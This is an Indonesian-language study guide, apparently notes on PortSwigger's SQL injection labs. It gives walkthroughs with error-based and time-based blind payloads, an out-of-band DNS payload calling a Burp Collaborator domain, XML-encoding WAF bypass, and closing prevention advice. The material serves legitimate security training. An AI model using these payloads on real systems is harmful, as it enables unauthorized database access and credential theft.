![Repeater — CAST integer (false)](images/lab-0.11-visible-error-based/05-cast-integer-false-0.11.png)

![Repeater — CAST integer (true)](images/lab-0.11-visible-error-based/06-cast-integer-true-0.11.png)

![Repeater — hapus cookie dan ulangi](images/lab-0.11-visible-error-based/10-clear-cookie-retry-0.11.png)

![Repeater — ekstrak username](images/lab-0.11-visible-error-based/07-extract-username-0.11.png)

![Repeater — LIMIT 1 username](images/lab-0.11-visible-error-based/08-limit-one-username-0.11.png)

![Repeater — ekstrak password](images/lab-0.11-visible-error-based/09-extract-password-0.11.png)

![Login — administrator](images/lab-0.11-visible-error-based/11-administrator-login-0.11.png)

![Lab solved — login sebagai administrator](images/lab-0.11-visible-error-based/12-lab-solved-0.11.png)

##### Tutorial

1. Kirim request `TrackingId` ke **Repeater**.
2. `TrackingId=...'` dan `TrackingId=...--` untuk konfirmasi.
3. `TrackingId=... ' AND CAST((SELECT 1) AS int)--`.
4. Username: `... ' AND 1=CAST((SELECT username FROM users) AS int)--`.
5. Password: `... ' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--`.
6. Login sebagai `administrator` — **lab selesai**.

##### Referensi

<details>
<summary>29. SQL Injection - Lab #18 Visible error-based SQL injection | Short Version — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=sAZV4z9rOVE
Tujuan: Dalam video ini, kita bahas Lab #18 di modul SQL injection Web Security Academy. Lab ini berisi kerentanan SQL injection. Aplikasi pakai cookie tracking untuk analitik, dan menjalankan kueri SQL yang berisi nilai cookie yang dikirimkan. Hasil kueri SQL tidak dikembalikan.
</details>

</details>

#### Mengeksploitasi Blind SQL Injection dengan Memicu Time Delay

Kalau aplikasi menangkap error basis data saat kueri SQL dieksekusi dan handle dengan graceful, tidak akan ada perbedaan di respons aplikasi. Artinya teknik sebelumnya untuk induksi error kondisional tidak bakal kerja.

Dalam situasi ini, sering memungkinkan mengeksploitasi kerentanan blind SQL injection dengan memicu time delay tergantung apakah kondisi yang disuntikkan true atau false. Karena kueri SQL biasanya diproses synchronous oleh aplikasi, menunda eksekusi kueri SQL juga menunda respons HTTP. Ini memungkinkan Anda menentukan kebenaran kondisi yang disuntikkan berdasarkan waktu yang dibutuhkan terima respons HTTP.

#### Mengeksploitasi Blind SQL Injection dengan Memicu Time Delay - Lanjutan

Teknik untuk memicu time delay spesifik ke tipe basis data yang dipakai. Misalnya, di Microsoft SQL Server, Anda bisa pakai berikut untuk uji kondisi dan memicu delay tergantung apakah ekspresi true:

```sql
'; IF (1=2) WAITFOR DELAY '0:0:10'--
'; IF (1=1) WAITFOR DELAY '0:0:10'--
```
- Input pertama tidak memicu delay, karena kondisi `1=2` false.
- Input kedua memicu delay 10 detik, karena kondisi `1=1` true.

Pakai teknik ini, kita bisa ambil data dengan uji satu karakter per satu waktu:

```sql
'; IF (SELECT COUNT(Username) FROM Users WHERE Username = 'Administrator' AND SUBSTRING(Password, 1,1) > 'm') = 1 WAITFOR DELAY '0:0{delay}'--
```

> **Catatan:** Ada berbagai cara memicu time delay dalam kueri SQL, dan teknik berbeda berlaku di tipe basis data berbeda. Untuk detail lebih lanjut, lihat [SQL injection cheatsheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

##### Lab: Blind SQL Injection dengan Time Delay dan Pengambilan Informasi

Lab ini berisi kerentanan blind SQL injection. Aplikasi pakai cookie tracking untuk analitik, dan menjalankan kueri SQL yang berisi nilai cookie yang dikirimkan.

<details>
<summary>Detail Lab, Screenshot & Walkthrough 0.12</summary>

Hasil kueri SQL tidak dikembalikan, dan aplikasi tidak merespons berbeda berdasarkan apakah kueri mengembalikan baris manapun atau menyebabkan error. Namun, karena kueri dieksekusi synchronous, memungkinkan memicu time delay kondisional untuk menyimpulkan informasi.

Basis data berisi tabel berbeda `users`, dengan kolom bernama `username` dan `password`. Anda perlu mengeksploitasi kerentanan blind SQL Injection untuk mengetahui password user `administrator`.

> **Catatan:** Anda bisa menemukan beberapa payload berguna di [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

**Screenshots:**

![Lab: blind SQLi dengan time delay — belum selesai](images/lab-0.12-blind-time-delays/access-lab-0.12.png)

![Burp — tangkap request ke Repeater](images/lab-0.12-blind-time-delays/capture-request-repeater-0.12.png)

![Repeater — pg_sleep(10) time delay](images/lab-0.12-blind-time-delays/test-pg-sleep-time-delay-0.12.png)

![Repeater — kondisi false (cepat)](images/lab-0.12-blind-time-delays/test-false-condition-0.12.png)

![Repeater — kondisi true (delayed)](images/lab-0.12-blind-time-delays/test-true-condition-0.12.png)

![Repeater — verifikasi tabel users](images/lab-0.12-blind-time-delays/identify-users-table-0.12.png)

![Repeater — verifikasi username zeroday](images/lab-0.12-blind-time-delays/verify-zeroday-username-0.12.png)

![Repeater — verifikasi username administrator](images/lab-0.12-blind-time-delays/verify-administrator-username-0.12.png)

![Repeater — panjang password = 1](images/lab-0.12-blind-time-delays/test-password-length-1-0.12.png)

![Repeater — panjang password = 10](images/lab-0.12-blind-time-delays/test-password-length-10-0.12.png)

![Repeater — panjang password = 20](images/lab-0.12-blind-time-delays/confirm-password-length-20-0.12.png)

![Repeater — uji karakter SUBSTRING](images/lab-0.12-blind-time-delays/test-password-character-0.12.png)

![Python — ekstraksi berbasis waktu](images/lab-0.12-blind-time-delays/extract-password-python-0.12.png)

![Login — administrator](images/lab-0.12-blind-time-delays/administrator-login-page-0.12.png)

![Lab solved — login sebagai administrator](images/lab-0.12-blind-time-delays/lab-completed-0.12.png)

##### Tutorial

1. Kirim request `TrackingId` ke **Repeater**.
2. Delay: `TrackingId=...'||(SELECT pg_sleep(10))||'` → ~10 dtk.
3. Kondisional: `TrackingId=...'||CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--`.
4. Tabel/user: `TrackingId=...'||(SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users)--`, lalu tambah `WHERE username='administrator'`.
5. Panjang: `...WHEN LENGTH(password)=20 THEN pg_sleep(10)...`.
6. Karakter: `...WHEN SUBSTRING(password,1,1)='a' THEN pg_sleep(10)...`.
7. Login sebagai `administrator` — **lab selesai**.

##### Referensi

<details>
<summary>30. SQL Injection - Lab #18 Visible error-based SQL injection | Short Version — Intigriti</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=xHzH00vyVHA
Tujuan: Dalam video ini, kita akan melihat cara mengambil data dari database PostgreSQL dengan memantau DB sleeps pakai fungsi pg_sleep(). 
</details>

<details>
<summary>31. SQL Injection - Lab #14 Blind SQL injection with time delays and information retrieval — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=L2e6wrNj4BA
Tujuan: Dalam video ini, kita bahas Lab #14 di trek SQL injection Web Security Academy. Lab ini berisi kerentanan blind SQL injection. Untuk menyelesaikan lab, kita mengeksploitasi kerentanan SQL injection time-based dan output password user administrator.
</details>

<details>
<summary>32. Blind SQL injection with time delays and information retrieval  — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=ogljCf4oR3E
Tujuan: Blind SQL injection with time delays and information retrieval
</details>

</details>

#### Mengeksploitasi Blind SQL Injection pakai Teknik Out-of-Band (OAST)

Aplikasi mungkin menjalankan kueri SQL yang sama seperti contoh sebelumnya tapi melakukannya asynchronous. Aplikasi lanjut memproses request user di thread asli. Kueri tetap rentan SQL Injection, tapi tidak ada teknik yang dijelaskan sejauh ini yang akan kerja. Respons aplikasi tidak bergantung pada kueri mengembalikan data, error basis data terjadi, atau waktu eksekusi kueri.

Dalam situasi ini, sering memungkinkan mengeksploitasi kerentanan blind SQL Injection dengan memicu interaksi jaringan out-of-band ke sistem yang Anda kontrol. Ini bisa dipicu berdasarkan kondisi yang disuntikkan untuk menyimpulkan info satu potong per satu waktu. Lebih berguna, data bisa diekfiltrasi langsung dalam interaksi jaringan.

Berbagai protokol jaringan bisa dipakai untuk tujuan ini, tapi biasanya paling efektif adalah DNS (domain name service). Banyak jaringan produksi mengizinkan egress bebas query DNS, karena mereka essential untuk operasi normal sistem produksi.

#### Mengeksploitasi Blind SQL Injection pakai Teknik Out-of-Band (OAST) - Lanjutan

Tool paling mudah dan andal untuk teknik out-of-band adalah Burp Collaborator. Ini server yang menyediakan implementasi custom berbagai layanan jaringan, termasuk DNS. Dia memungkinkan Anda deteksi kapan interaksi jaringan terjadi akibat mengirim payload individual ke aplikasi rentan. Burp Suite Professional menyertakan built-in client yang dikonfigurasi kerja dengan Burp Collaborator.

Teknik untuk memicu query DNS spesifik ke tipe basis data yang dipakai. Misalnya, input berikut di Microsoft SQL Server bisa dipakai untuk menyebabkan DNS lookup di domain tertentu:

```sql
'; exec master..xp_dirtree '//0efdymgw1o5w9inae8mg4dfrgim9ay.burpcollaborator.net/a'--
```

Ini menyebabkan basis data melakukan lookup untuk domain berikut:
```sql
0efdymgw1o5w9inae8mg4dfrgim9ay.burpcollaborator.net
```

Anda bisa pakai Burp Collaborator untuk generate subdomain unik dan polling server Collaborator untuk konfirmasi kapan DNS lookup terjadi.

##### Lab: Blind SQL Injection dengan Interaksi Out-of-Band

Lab ini berisi kerentanan blind SQL injection. Aplikasi pakai cookie tracking untuk analitik, dan menjalankan kueri SQL yang berisi nilai cookie yang dikirimkan.

<details>
<summary>Detail Lab, Screenshot & Walkthrough 0.13</summary>

Kueri SQL dieksekusi asynchronous dan tidak punya efek ke respons aplikasi. Namun, Anda bisa memicu interaksi out-of-band dengan domain eksternal.

Untuk menyelesaikan lab, eksploitasi kerentanan SQL injection untuk menyebabkan DNS lookup ke Burp Collaborator.

> **Catatan:** Untuk mencegah platform Academy dipakai menyerang pihak ketiga, firewall kami blokir interaksi antara lab dan sistem eksternal sembarangan. Untuk menyelesaikan lab, Anda harus pakai server public default Burp Collaborator.

> Anda bisa temukan beberapa payload berguna di SQL injection cheat sheet[https://portswigger.net/web-security/sql-injection/cheat-sheet].

##### Tutorial

1. Lab ini membutuhkan **Burp Collaborator** (Burp Suite Professional).
2. **Tidak dikerjakan** — dilewati karena butuh server public default Burp Collaborator.

##### Referensi

<details>
<summary>33. SQL Injection - Lab #15 Blind SQL injection with out-of-band interaction — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=-t4cr5uRzzA
Tujuan: Lab ini berisi kerentanan blind SQL injection. Untuk menyelesaikan lab, kita mengeksploitasi kerentanan SQL injection untuk menyebabkan DNS lookup ke Burp Collaborator.
</details>

<details>
<summary>34. Blind SQL injection with out-of-band interaction — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=dP4fGg11whc
Tujuan: Blind SQL injection with out-of-band interaction
</details>

</details>

##### Lab: Blind SQL Injection dengan Ekfiltrasi Data Out-of-Band

Lab ini berisi kerentanan blind SQL Injection. Aplikasi pakai cookie tracking untuk analitik, dan menjalankan kueri SQL yang berisi nilai cookie yang dikirimkan.

Kueri SQL dieksekusi asynchronous dan tidak punya efek ke respons aplikasi. Namun, Anda bisa memicu interaksi out-of-band dengan domain eksternal.

<details>
<summary>Detail Lab, Screenshot & Walkthrough 0.14</summary>

Basis data berisi tabel berbeda bernama `users`, dengan kolom bernama `username` dan `password`. Anda perlu mengeksploitasi kerentanan blind SQL Injection untuk mengetahui password user `administrator`.

Untuk menyelesaikan lab, login sebagai user `administrator`.

> **Catatan:** Untuk mencegah platform Academy dipakai menyerang pihak ketiga, firewall kami blokir interaksi antara lab dan sistem eksternal sembarangan. Untuk menyelesaikan lab, Anda harus pakai server public default Burp Collaborator.

##### Tutorial

1. Lab ini membutuhkan **Burp Collaborator** (Burp Suite Professional).
2. **Tidak dikerjakan** — dilewati karena butuh server public default Burp Collaborator.

##### Referensi

<details>
<summary>35. SQL Injection - Lab #16 Blind SQL injection with out of band data exfiltration — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=KOaDan0UqFs
Tujuan: Lab ini berisi kerentanan blind SQL injection. Untuk menyelesaikan lab, kita mengeksploitasi kerentanan SQL injection out-of-band untuk output password administrator.
</details>

<details>
<summary>36. Blind SQL injection with out-of-band data exfiltration — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=-ReGzKgrOd4
Tujuan: Video ini menunjukkan solusi lab "Blind SQL injection with out-of-band data exfiltration" dari Web Security Academy (Portswigger)
</details>

</details>

## SQL Injection di Konteks Berbeda

Di lab sebelumnya, Anda butuh query string untuk menyuntikkan payload SQL berbahaya. Namun, Anda bisa melakukan serangan SQL Injection pakai input kontrol apa pun yang diproses sebagai kueri SQL oleh aplikasi. Misalnya, beberapa website ambil input dalam format JSON atau XML dan pakai ini untuk kueri basis data.

Format berbeda ini mungkin memberikan cara berbeda untuk mengobfuscate serangan yang biasanya diblokir karena WAF dan mekanisme pertahanan lain. Implementasi lemah sering cari keyword SQL injection umum di dalam request, jadi Anda mungkin bisa bypass filter ini dengan encoding atau escaping karakter di keyword yang dilarang. Contoh, SQL injection berbasis XML berikut pakai escape sequence XML untuk encode karakter `S` di `SELECT`.

```xml
<stockCheck>
    <productId>123</productId>
    <storeId>999 &#x53;ELECT * FROM information_schema.tables</storeId>
</stockCheck>
```

Ini akan di-decode server-side sebelum dikirim ke interpreter SQL.

#### Lab: SQL Injection dengan Filter Bypass via XML Encoding

Lab ini berisi kerentanan SQL injection di fitur stock check. Hasil dari kueri dikembalikan di respons aplikasi, jadi Anda bisa pakai serangan UNION untuk ambil data dari tabel lain.

<details>
<summary>Detail Lab, Screenshot & Walkthrough 0.15</summary>

Basis data berisi tabel `users`, yang berisi username dan password user terdaftar. Untuk menyelesaikan lab, lakukan serangan SQL injection untuk ambil kredensial user admin, lalu login ke akun mereka.

> **Catatan:** Web application firewall (WAF) akan blokir request yang berisi tanda-tanda jelas serangan SQL injection. Anda perlu cari cara untuk obfuscate kueri berbahaya Anda untuk bypass filter ini. Kami sarankan pakai ekstensi Hackvektor untuk ini.

**Screenshots:**

![Lab: SQLi bypass filter via XML encoding — belum selesai](images/lab-0.15-xml-filter-bypass/open-lab-0.15.png)

![Burp — tangkap POST /product/stock](images/lab-0.15-xml-filter-bypass/capture-xml-request-repeater-0.15.png)

![Repeater — SQLi biasa diblokir WAF](images/lab-0.15-xml-filter-bypass/sql-injection-waf-blocked-0.15.png)

![Hackvertor — encoding hex entity](images/lab-0.15-xml-filter-bypass/hex-entities-encoding-0.15.png)

![Repeater — uji time-based (encoded)](images/lab-0.15-xml-filter-bypass/time-based-sqli-test-0.15.png)

![Repeater — ORDER BY 1 (encoded)](images/lab-0.15-xml-filter-bypass/order-by-1-column-test-0.15.png)

![Repeater — ORDER BY 2 error](images/lab-0.15-xml-filter-bypass/order-by-2-column-error-0.15.png)

![Repeater — UNION SELECT NULL (encoded)](images/lab-0.15-xml-filter-bypass/union-select-null-test-0.15.png)

![Repeater — enumerasi information_schema](images/lab-0.15-xml-filter-bypass/information-schema-table-enumeration-0.15.png)

![Repeater — temukan tabel users](images/lab-0.15-xml-filter-bypass/users-table-discovery-0.15.png)

![Repeater — enumerasi kolom users](images/lab-0.15-xml-filter-bypass/users-table-column-enumeration-0.15.png)

![Repeater — ekstrak usernames and passwords](images/lab-0.15-xml-filter-bypass/extract-usernames-passwords-0.15.png)

![Login — administrator](images/lab-0.15-xml-filter-bypass/administrator-login-0.15.png)

![Lab solved — login sebagai administrator](images/lab-0.15-xml-filter-bypass/lab-solved-0.15.png)

#### Tutorial

##### Tutorial

1. Tangkap request `POST /product/stock` dan kirim ke **Repeater**.
2. SQLi biasa diblokir WAF (`1; select pg_sleep(10)--`).
3. Hex-encode entity XML payload (Hackvertor) untuk bypass filter.
4. `ORDER BY 4--` ter-encode → error; `UNION SELECT NULL--` → `200`.
5. Enumerasi tabel/kolom via `information_schema` (hex-encoded).
6. `UNION SELECT username||'~'||password FROM users--` → ekstrak kredensial.
7. Login sebagai `administrator` — **lab selesai**.

##### Referensi

<details>
<summary>37. SQL Injection - Lab #17 SQL injection with filter bypass via XML encoding — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=ELdyZm0nK4g
Tujuan: Lab ini berisi kerentanan SQL injection di fitur stock check. Hasil dari kueri dikembalikan di respons aplikasi, jadi Anda bisa pakai serangan UNION untuk ambil data dari tabel lain.
</details>

<details>
<summary>38. SQL injection with Filter Bypass via XML Encoding — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=2iqMm0gMyHk
Tujuan: Belajar kerentanan SQL Injection. Dalam video ini, kita akan lihat cara mengeksploitasi kerentanan SQLi, bypass filter WAF via XML encoding. Kita juga akan jelajahi SQLMap tamper scripts dan [coba] debug masalah encoding.
</details>

</details>

## Second-order SQL Injection

First-order SQL injection terjadi saat aplikasi memproses input user dari request HTTP dan memasukkan input ke kueri SQL dengan cara tidak aman.

Second-order SQL injection terjadi saat aplikasi ambil input user ke basis data, tapi tidak ada kerentanan di titik di mana data disimpan. Nanti, saat handle request HTTP berbeda, aplikasi ambil data tersimpan dan masukkan ke kueri SQL dengan cara tidak aman. Karena itu, second-order SQL injection juga dikenal sebagai stored SQL Injection.

Second-order SQL Injection sering terjadi di situasi di mana developer sadar soal kerentanan SQL injection, dan jadi handle aman penempatan input awal ke basis data. Saat data nanti diproses, dianggap aman, karena sebelumnya diletakkan ke basis data aman. Di titik ini, data dihandle dengan cara tidak aman, karena developer salah anggap itu trusted.

## Cara Mencegah SQL Injection

Anda mencegah instance SQL injection pakai parameterized queries bukan string concatenation di dalam kueri. Parameterized queries ini juga dikenal sebagai "prepared statements".

Kode berikut rentan SQL injection karena input user dikonkatenasi langsung ke kueri:

```sql
String query = "SELECT * FROM products WHERE category = '"+ input + "'";
Statement statement = connection.createStatement();
ResultSet resultSet = statement.executeQuery(query);
```

Anda bisa tulis ulang kode ini cara yang mencegah input user mengganggu struktur kueri:

```SQL
PreparedStatement statement = connection.prepareStatement("SELECT * FROM products WHERE category = ?");
statement.setString(1, input);
ResultSet resultSet = statement.executeQuery();
```

### Cara Mencegah SQL Injection - Lanjutan

Anda bisa pakai parameterized queries untuk situasi mana pun di mana input tidak trusted muncul sebagai data di dalam kueri, termasuk klausa `WHERE` dan nilai di statement `INSERT` atau `UPDATE`. Mereka tidak bisa dipakai untuk handle input tidak trusted di bagian lain kueri, seperti nama tabel atau kolom, atau klausa `ORDER BY`. Fungsionalitas aplikasi yang meletakkan data tidak trusted ke bagian-bagian kueri ini butuh pendekatan berbeda, seperti:

- Whitelisting nilai input yang diizinkan.
- Pakai logika berbeda untuk deliver perilaku yang dibutuhkan.

Agar parameterized query efektif mencegah SQL injection, string yang dipakai di kueri harus selalu konstanta hard-coded. Jangan pernah berisi data variabel dari asal manapun. Jangan tergoda memutuskan case-by-case apakah item data trusted, dan lanjut pakai string concatenation di dalam kueri untuk case yang dianggap aman. Mudah bikin kesalahan soal asal data mungkin, atau perubahan di kode lain meng-contaminate data trusted.

## Selamat! Anda telah menyelesaikan SQL Injection.

**SQL Injection (SQLi)**

Learning path ini memperkenalkan SQL Injection (SQLi), salah satu kerentanan keamanan web yang kritis. Anda telah mempelajari cara mendeteksi dan mengeksploitasi SQL Injection untuk menemukan data tersembunyi, memanipulasi perilaku aplikasi, serta memahami teknik-teknik penting untuk mengamankan aplikasi dari serangan SQLi.

[PortSwigger – SQL Injection Learning Path](https://portswigger.net/web-security/learning-paths/sql-injection)

**Status:** Selesai ✓